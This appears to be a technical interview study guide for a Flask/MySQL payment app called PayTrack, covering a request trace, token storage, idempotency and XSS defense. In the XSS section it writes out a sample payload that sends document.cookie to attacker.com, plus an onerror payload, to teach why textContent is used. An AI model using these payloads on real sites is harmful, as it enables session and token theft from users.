# PayTrack — Technical Interview Preparation Guide (Day 8: Frontend & API Integration)

This guide contains all core interview questions, conceptual explanations, architectural justifications, code snippets, and model answers covering **Day 8 (Frontend Architecture, End-to-End Traces, DOM XSS Defense, and API Integration)** for your Dell Technologies Software Engineering Intern interview.

---

## Table of Contents
1. [Day 8 Core Theme: Client-Server Separation & Untrusted Frontend](#day-8-core-theme-client-server-separation--untrusted-frontend)
2. [End-to-End Execution Trace: Form Click to MySQL Commit & Back](#end-to-end-execution-trace-form-click-to-mysql-commit--back)
3. [DOM Cross-Site Scripting (XSS) Defense: `textContent` vs. `innerHTML`](#dom-cross-site-scripting-xss-defense-textcontent-vs-innerhtml)
4. [Token Storage Architecture: `sessionStorage` vs. `localStorage` vs. Cookies](#token-storage-architecture-sessionstorage-vs-localstorage-vs-cookies)
5. [Client-Side Idempotency Generation & Duplicate Submission Defense](#client-side-idempotency-generation--duplicate-submission-defense)
6. [Quick-Fire Summary for Mock Interviews (Day 8)](#quick-fire-summary-for-mock-interviews-day-8)

---

## Day 8 Core Theme: Client-Server Separation & Untrusted Frontend

In enterprise and financial systems, the frontend is merely a presentation layer and input collector. The browser environment is publicly accessible and completely untrusted.

### The Golden Rule of Financial Frontends:
1. **The browser never decides money:** Balances, fees, limits, and approvals are calculated strictly in the backend.
2. **The browser never decides payment outcomes:** An optimistic UI update is never proof of a transaction.
3. **The browser identity is ignored:** The sender's ID is derived exclusively from the verified JWT access token, never from form fields.

---

## End-to-End Execution Trace: Form Click to MySQL Commit & Back

### Interview Question: *"Can you trace what happens under the hood when a user clicks 'Send Transfer' in PayTrack?"*

```
[Browser: send_money.html]
  1. User fills receiver email and amount (e.g. ₹500.00).
  2. JavaScript validates amount format using regex: ^\d+(\.\d{1,2})?$.
  3. JavaScript generates a unique UUID idempotency key.
  4. fetch() issues HTTP POST /api/payments with Authorization: Bearer <JWT> and JSON body.
         │
         ▼ (HTTP Network Call)
[Flask Backend: routes/payments.py]
  5. Flask receives request; passes through @require_jwt decorator.
  6. PyJWT cryptographically verifies HS256 signature and expiration.
  7. User identity (sender_user_id) is placed on request context: flask.g.current_user_id.
  8. JSON body is extracted; handler calls PaymentService.process_payment(conn, sender_id, data).
         │
         ▼
[Service Layer: services/payment_service.py]
  9. Validates receiver != sender and amount > 0.
 10. Opens MySQL transaction (autocommit=False).
 11. Idempotency Pre-Check: Executes locking read on (sender_id, idempotency_key) FOR UPDATE.
 12. Ascending Row Locking: Sorts IDs (min(ID) then max(ID)) and locks accounts with SELECT ... FOR UPDATE.
 13. Evaluates Real-Time Fraud Engine: Checks frequency rules (5-min window) and high-value threshold (>₹10,000).
 14. Balance Verification: Confirms sender's locked balance >= amount.
 15. Deducts sender balance, credits receiver balance via UserRepository.update_balance.
 16. Records audit entry via TransactionRepository.create_transaction(status='SUCCESS').
 17. Executes conn.commit(). Both balance updates and transaction record persist atomically.
         │
         ▼
[HTTP Response]
 18. Flask returns HTTP 200 OK with JSON: {"success": true, "status": "SUCCESS", "transaction_id": 105, ...}.
         │
         ▼
[Browser DOM Rendering: send_money.js]
 19. api.js parses JSON response.
 20. send_money.js safely renders confirmation badge into the DOM using element.textContent.
 21. Generates a fresh idempotency key for subsequent transfers.
```

---

## DOM Cross-Site Scripting (XSS) Defense: `textContent` vs. `innerHTML`

### Q1. Why did PayTrack mandate the use of `textContent` instead of `innerHTML` when rendering API responses?
- **The Vulnerability (DOM-based Stored Cross-Site Scripting - XSS):**
  - Suppose an attacker registers with the name: `<script>fetch('http://attacker.com/steal?cookie=' + document.cookie)</script>` or `<img src=x onerror=alert('Hacked')>`.
  - When Alice logs into her dashboard, the application renders her recent transactions, including transfers received from that attacker.
  - If the frontend used `innerHTML`:
    ```javascript
    // DANGEROUS! Evaluates malicious HTML/scripts
    cell.innerHTML = tx.counterparty_name;
    ```
    The browser executes the attacker's JavaScript in Alice's session, stealing her access token or performing unauthorized payments!
- **The PayTrack Defense (`dashboard.js`, `transactions.js`):**
  - We exclusively use `textContent`:
    ```javascript
    // SAFE! Treats input strictly as plain text string
    const partyName = document.createElement("div");
    partyName.textContent = tx.counterparty_name;
    ```
  - The browser renders the raw characters literally without parsing them as HTML tags or script elements, completely eliminating DOM XSS.

---

## Token Storage Architecture: `sessionStorage` vs. `localStorage` vs. Cookies

### Q2. Why did PayTrack choose `sessionStorage` for storing the JWT access token?
- **`localStorage`:**
  - Persists permanently across browser sessions and tabs until explicitly cleared.
  - Vulnerable to persistent token theft if another user uses the same shared device.
- **`sessionStorage`:**
  - Scoped strictly to the active browser tab.
  - **Automatically purged** the instant the user closes the browser tab or window.
  - Ideal for financial banking demos: closing the tab acts as an automatic logout.
- **`HttpOnly` Secure Cookies (Production Gold Standard):**
  - In commercial banking systems, tokens are stored in `HttpOnly`, `Secure`, `SameSite=Strict` cookies that JavaScript cannot access, eliminating XSS token exfiltration.
  - In PayTrack's educational baseline, `sessionStorage` with explicit `Bearer` header injection demonstrates the mechanics of JWT transport and stateless REST APIs.

---

## Client-Side Idempotency Generation & Duplicate Submission Defense

### Q3. How does the frontend prevent double-charging when a user double-clicks the "Send Transfer" button?
- **Defense Layer 1 (UI State):**
  - The submit button is immediately disabled upon click: `submitBtn.disabled = true; submitBtn.textContent = 'Processing...';`.
- **Defense Layer 2 (Client Idempotency Key):**
  - When `send_money.html` loads, JavaScript generates a unique UUID (e.g. `pt-4f8a...`).
  - If a user triggers two rapid requests (or double-clicks before JS disables the button), both HTTP requests carry the **exact same idempotency key**.
  - Even if both requests hit Flask worker threads simultaneously:
    - MySQL enforces `UNIQUE (sender_user_id, idempotency_key)`.
    - The first thread acquires row locks and completes the transfer.
    - The second thread detects the existing transaction, performs zero balance movement, and replays the original result with `idempotent_replay: true`.

---

## Quick-Fire Summary for Mock Interviews (Day 8)

| Interview Question | 10-Second Executive Summary |
| :--- | :--- |
| *Why is frontend validation alone insufficient?* | Attackers bypass browsers and send direct HTTP requests via `curl` or Postman; all rules must be re-validated in the backend. |
| *How do you prevent DOM XSS when rendering user names?* | Use `textContent` instead of `innerHTML`; browser renders input as literal text without evaluating embedded scripts. |
| *Why store JWT in `sessionStorage`?* | Tab-scoped lifecycle; closing the tab immediately purges the token, preventing unauthorized access on shared devices. |
| *Where does the authenticated sender ID come from?* | Exclusively extracted from the cryptographically verified JWT token header (`g.current_user_id`), never trusted from client payloads. |
| *How does the frontend handle expired tokens?* | `api.js` intercepts HTTP 401 responses, purges `sessionStorage`, and redirects the user to `login.html`. |
| *Why generate idempotency keys on the client?* | Allows upstream clients to safely retry failed network requests without causing duplicate financial debits. |
